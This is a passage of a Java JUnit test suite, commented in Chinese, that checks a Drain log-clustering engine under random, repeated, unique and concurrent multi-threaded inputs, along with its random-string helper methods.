    class ContinuousParsingStabilityTests {

        @Test
        @DisplayName("引擎應能連續解析大量隨機日誌")
        void shouldHandleContinuousRandomParsing() {
            DrainEngine engine = createEngine();
            int parseCount = 1000;

            assertDoesNotThrow(() -> {
                for (int i = 0; i < parseCount; i++) {
                    String input = generateRandomString(10, 200);
                    ParseResult result = engine.parse(input);
                    assertNotNull(result);
                }
            });

            // 驗證引擎狀態正常
            assertTrue(engine.getClusterCount() > 0);
        }

        @Test
        @DisplayName("引擎應能處理混合輸入模式")
        void shouldHandleMixedInputPatterns() {
            DrainEngine engine = createEngine();

            assertDoesNotThrow(() -> {
                for (int i = 0; i < 500; i++) {
                    String input;
                    int choice = random.nextInt(5);
                    switch (choice) {
                        case 0 -> input = generateRandomString(1, 100);
                        case 1 -> input = generateRandomStringWithSpecialChars(50);
                        case 2 -> input = generateRandomLogLikeString();
                        case 3 -> input = "";
                        default -> input = "   \t\n   ";
                    }
                    ParseResult result = engine.parse(input);
                    assertNotNull(result);
                }
            });
        }

        @RepeatedTest(10)
        @DisplayName("引擎應能在重置後正常運作")
        void shouldWorkAfterReset() {
            DrainEngine engine = createEngine();

            // 第一輪解析
            for (int i = 0; i < 100; i++) {
                engine.parse(generateRandomString(10, 100));
            }
            int firstRoundClusters = engine.getClusterCount();
            assertTrue(firstRoundClusters > 0);

            // 重置
            engine.reset();
            assertEquals(0, engine.getClusterCount());

            // 第二輪解析
            for (int i = 0; i < 100; i++) {
                String input = generateRandomString(10, 100);
                assertDoesNotThrow(() -> {
                    ParseResult result = engine.parse(input);
                    assertNotNull(result);
                });
            }
            assertTrue(engine.getClusterCount() > 0);
        }

        @Test
        @DisplayName("引擎應能處理大量唯一行並保持合理的叢集數量")
        void testManyUniqueLines() {
            DrainEngine engine = createEngine();

            // 測試參數
            final int TOTAL_LINES = 10000;
            final int MAX_EXPECTED_CLUSTERS = 1000; // 預期叢集數量應小於輸入的 1/10

            // 處理 10000 行不同的日誌
            assertDoesNotThrow(() -> {
                for (int i = 0; i < TOTAL_LINES; i++) {
                    // 產生唯一的日誌行，結合隨機內容和索引確保每行都不同
                    String uniqueLog = generateUniqueLogLine(i);
                    ParseResult result = engine.parse(uniqueLog);

                    // 驗證每次解析都能成功
                    assertNotNull(result, "ParseResult should not be null for line " + i);
                    assertNotNull(result.template(), "Template should not be null for line " + i);
                    assertNotNull(result.maskedLine(), "MaskedLine should not be null for line " + i);
                    assertTrue(result.clusterId() > 0, "ClusterId should be positive for line " + i);
                }
            }, "Engine should handle 10000 unique log lines without exception");

            // 驗證叢集數量在合理範圍內
            int clusterCount = engine.getClusterCount();
            assertTrue(clusterCount > 0,
                    "Cluster count should be greater than 0");
            assertTrue(clusterCount < MAX_EXPECTED_CLUSTERS,
                    "Cluster count (" + clusterCount + ") should be less than " + MAX_EXPECTED_CLUSTERS +
                            " (1/10 of input lines). Too many clusters indicate poor log grouping.");

            // 輸出統計資訊以便除錯
            System.out.println("testManyUniqueLines 統計:");
            System.out.println("  - 總輸入行數: " + TOTAL_LINES);
            System.out.println("  - 叢集數量: " + clusterCount);
            System.out.println("  - 壓縮比: " + String.format("%.2f%%", (double) clusterCount / TOTAL_LINES * 100));
        }

        /**
         * 產生唯一的日誌行。
         * <p>
         * 此方法產生的日誌行具有相似的結構但包含不同的變數部分，
         * 用於測試 Drain 演算法的日誌聚類能力。
         * </p>
         *
         * @param index 日誌索引，用於確保唯一性
         * @return 唯一的日誌行
         */
        private String generateUniqueLogLine(int index) {
            String[] levels = {"DEBUG", "INFO", "WARN", "ERROR", "TRACE"};
            String[] components = {"UserService", "AuthManager", "DatabasePool", "CacheService",
                    "ApiGateway", "OrderProcessor", "PaymentService", "NotificationService"};
            String[] actions = {"started", "stopped", "processing", "completed", "failed",
                    "retrying", "initialized", "terminated", "connected", "disconnected"};

            StringBuilder sb = new StringBuilder();

            // 使用固定種子結合索引產生可重現的偽隨機值
            int seed = index * 31;

            // 時間戳（使用索引變化）
            sb.append(String.format("%04d-%02d-%02d %02d:%02d:%02d.%03d",
                    2020 + (seed % 5),
                    1 + (seed % 12),
                    1 + (seed % 28),
                    (seed % 24),
                    (seed % 60),
                    ((seed * 7) % 60),
                    (index % 1000)));

            sb.append(" ");

            // 日誌等級
            sb.append(levels[seed % levels.length]);
            sb.append(" ");

            // 元件名稱
            sb.append("[").append(components[(seed / 5) % components.length]).append("]");
            sb.append(" ");

            // 動作
            sb.append(actions[(seed / 7) % actions.length]);
            sb.append(" ");

            // 變數部分：request_id 使用索引確保唯一
            sb.append("request_id=").append(100000 + index);

            // 添加 user_id
            sb.append(" user_id=").append(1000 + (index % 500));

            // 添加 duration
            sb.append(" duration=").append(10 + (index % 5000)).append("ms");

            // 添加 IP 位址（部分變化）
            sb.append(" ip=").append(192).append(".")
                    .append(168).append(".")
                    .append(1 + (index / 256) % 255).append(".")
                    .append(1 + index % 255);

            return sb.toString();
        }

        @Test
        @DisplayName("同一行重複解析應保持 Cluster ID 穩定且只產生一個叢集")
        void testRepeatedParsing() {
            DrainEngine engine = createEngine();

            // 測試參數
            final int REPEAT_COUNT = 10000;
            final String TEST_LOG = "2024-01-15 10:30:45.123 INFO [UserService] User login successful user_id=12345 ip=192.168.1.100 duration=150ms";

            // 第一次解析，記錄 cluster ID
            ParseResult firstResult = engine.parse(TEST_LOG);
            assertNotNull(firstResult, "第一次解析結果不應為 null");
            assertNotNull(firstResult.template(), "模板不應為 null");
            assertNotNull(firstResult.maskedLine(), "遮罩行不應為 null");
            assertTrue(firstResult.clusterId() > 0, "Cluster ID 應為正數");

            long expectedClusterId = firstResult.clusterId();
            String expectedTemplate = firstResult.template();

            // 重複解析 10000 次
            for (int i = 1; i < REPEAT_COUNT; i++) {
                ParseResult result = engine.parse(TEST_LOG);

                // 驗證每次解析的 cluster ID 都相同
                assertEquals(expectedClusterId, result.clusterId(),
                        "第 " + (i + 1) + " 次解析的 Cluster ID 應與第一次相同");

                // 驗證模板也保持一致
                assertEquals(expectedTemplate, result.template(),
                        "第 " + (i + 1) + " 次解析的模板應與第一次相同");
            }

            // 驗證只產生一個叢集
            assertEquals(1, engine.getClusterCount(),
                    "同一行重複解析 " + REPEAT_COUNT + " 次應只產生一個叢集");

            // 輸出統計資訊
            System.out.println("testRepeatedParsing 統計:");
            System.out.println("  - 重複解析次數: " + REPEAT_COUNT);
            System.out.println("  - Cluster ID: " + expectedClusterId);
            System.out.println("  - 模板: " + expectedTemplate);
            System.out.println("  - 叢集數量: " + engine.getClusterCount());
        }
    }

    @Nested
    @DisplayName("併發解析測試")
    class ConcurrentParsingTests {

        /**
         * 併發測試的執行緒數量。
         */
        private static final int THREAD_COUNT = 10;

        /**
         * 每個執行緒解析的日誌行數。
         */
        private static final int LOGS_PER_THREAD = 1000;

        /**
         * 併發測試的超時時間（秒）。
         */
        private static final int TIMEOUT_SECONDS = 60;

        @RepeatedTest(100)
        @DisplayName("引擎應能安全處理多執行緒併發解析")
        void testConcurrentParsing() throws InterruptedException {
            // 建立共用的 DrainEngine 實例
            DrainEngine engine = createEngine();

            // 用於追蹤錯誤
            AtomicBoolean hasError = new AtomicBoolean(false);
            AtomicInteger successCount = new AtomicInteger(0);
            AtomicInteger errorCount = new AtomicInteger(0);

            // 使用 CountDownLatch 確保所有執行緒同時開始
            CountDownLatch startLatch = new CountDownLatch(1);
            CountDownLatch doneLatch = new CountDownLatch(THREAD_COUNT);

            // 建立執行緒池
            ExecutorService executor = Executors.newFixedThreadPool(THREAD_COUNT);

            try {
                // 提交任務
                for (int t = 0; t < THREAD_COUNT; t++) {
                    final int threadId = t;
                    executor.submit(() -> {
                        try {
                            // 等待所有執行緒就緒
                            startLatch.await();

                            // 每個執行緒使用自己的 Random 實例以避免競爭
                            Random threadRandom = new Random(DEFAULT_SEED + threadId);

                            for (int i = 0; i < LOGS_PER_THREAD; i++) {
                                try {
                                    // 產生隨機日誌字串
                                    String logLine = generateLogLineForThread(threadRandom, threadId, i);

                                    // 執行解析
                                    ParseResult result = engine.parse(logLine);

                                    // 驗證結果
                                    assertNotNull(result, "ParseResult should not be null");
                                    assertNotNull(result.template(), "Template should not be null");
                                    assertNotNull(result.maskedLine(), "MaskedLine should not be null");
                                    assertTrue(result.clusterId() > 0, "ClusterId should be positive");

                                    successCount.incrementAndGet();
                                } catch (Exception e) {
                                    hasError.set(true);
                                    errorCount.incrementAndGet();
                                    // 記錄第一個錯誤以便除錯
                                    if (errorCount.get() == 1) {
                                        System.err.println("Thread " + threadId + " encountered error: " + e.getMessage());
                                        e.printStackTrace();
                                    }
                                }
                            }
                        } catch (InterruptedException e) {
                            Thread.currentThread().interrupt();
                            hasError.set(true);
                        } finally {
                            doneLatch.countDown();
                        }
                    });
                }

                // 釋放所有執行緒同時開始
                startLatch.countDown();

                // 等待所有執行緒完成
                boolean completed = doneLatch.await(TIMEOUT_SECONDS, TimeUnit.SECONDS);

                // 驗證測試結果
                assertTrue(completed, "Concurrent parsing should complete within timeout (possible deadlock)");
                assertFalse(hasError.get(), "No exceptions should occur during concurrent parsing. " +
                        "Success: " + successCount.get() + ", Errors: " + errorCount.get());

                int expectedTotal = THREAD_COUNT * LOGS_PER_THREAD;
                assertEquals(expectedTotal, successCount.get(),
                        "All parse operations should succeed");

                // 驗證引擎狀態正常
                assertTrue(engine.getClusterCount() > 0,
                        "Engine should have created clusters");

            } finally {
                // 關閉執行緒池
                executor.shutdown();
                if (!executor.awaitTermination(5, TimeUnit.SECONDS)) {
                    executor.shutdownNow();
                }
            }
        }

        /**
         * 為指定執行緒產生測試用的日誌行。
         *
         * @param random   執行緒專用的隨機數產生器
         * @param threadId 執行緒 ID
         * @param lineNum  行號
         * @return 測試用的日誌行
         */
        private String generateLogLineForThread(Random random, int threadId, int lineNum) {
            String[] levels = {"DEBUG", "INFO", "WARN", "ERROR"};
            String[] components = {"UserService", "AuthManager", "DatabasePool", "CacheService", "ApiGateway"};
            String[] actions = {"started", "stopped", "processing", "completed", "failed"};

            StringBuilder sb = new StringBuilder();

            // 時間戳
            sb.append(String.format("%04d-%02d-%02d %02d:%02d:%02d.%03d",
                    2020 + random.nextInt(5),
                    1 + random.nextInt(12),
                    1 + random.nextInt(28),
                    random.nextInt(24),
                    random.nextInt(60),
                    random.nextInt(60),
                    random.nextInt(1000)));

            sb.append(" ");
            sb.append(levels[random.nextInt(levels.length)]);
            sb.append(" [Thread-").append(threadId).append("]");
            sb.append(" [").append(components[random.nextInt(components.length)]).append("]");
            sb.append(" ").append(actions[random.nextInt(actions.length)]);
            sb.append(" request_id=").append(random.nextInt(1000000));
            sb.append(" line=").append(lineNum);

            // 隨機添加 IP 位址
            if (random.nextBoolean()) {
                sb.append(" ip=").append(random.nextInt(256)).append(".")
                        .append(random.nextInt(256)).append(".")
                        .append(random.nextInt(256)).append(".")
                        .append(random.nextInt(256));
            }

            // 隨機添加 duration
            if (random.nextBoolean()) {
                sb.append(" duration=").append(random.nextInt(5000)).append("ms");
            }

            return sb.toString();
        }
    }

    @Nested
    @DisplayName("輔助方法測試")
    class HelperMethodTests {

        @Test
        @DisplayName("generateRandomString 應產生指定長度的字串")
        void generateRandomStringShouldProduceCorrectLength() {
            for (int length = 0; length <= 100; length++) {
                String result = generateRandomString(length);
                assertEquals(length, result.length());
            }
        }

        @Test
        @DisplayName("generateRandomString 長度為負數應拋出例外")
        void generateRandomStringShouldThrowForNegativeLength() {
            assertThrows(IllegalArgumentException.class, () -> generateRandomString(-1));
        }

        @Test
        @DisplayName("generateRandomString 範圍版本應產生正確範圍內的長度")
        void generateRandomStringRangeShouldProduceCorrectLength() {
            for (int i = 0; i < 100; i++) {
                String result = generateRandomString(10, 20);
                assertTrue(result.length() >= 10 && result.length() <= 20);
            }
        }

        @Test
        @DisplayName("createEngine 應建立可用的引擎實例")
        void createEngineShouldCreateWorkingInstance() {
            DrainEngine engine = createEngine();
            assertNotNull(engine);
            assertEquals(0, engine.getClusterCount());

            ParseResult result = engine.parse("test log message");
            assertNotNull(result);
            assertEquals(1, engine.getClusterCount());
        }

        @Test
        @DisplayName("createEngineWithNoMask 應建立不進行遮罩的引擎")
        void createEngineWithNoMaskShouldNotMask() {
            DrainEngine engine = createEngineWithNoMask();
            String inputWithNumber = "test 12345 message";

            ParseResult result = engine.parse(inputWithNumber);

            // 不進行遮罩，所以 maskedLine 應該與原始輸入相同
            assertEquals(inputWithNumber, result.maskedLine());
        }

        @Test
        @DisplayName("setSeed 應影響隨機數產生")
        void setSeedShouldAffectRandomGeneration() {
            setSeed(42L);
            String first = generateRandomString(100);

            setSeed(42L);
            String second = generateRandomString(100);

            assertEquals(first, second);
        }
    }
}
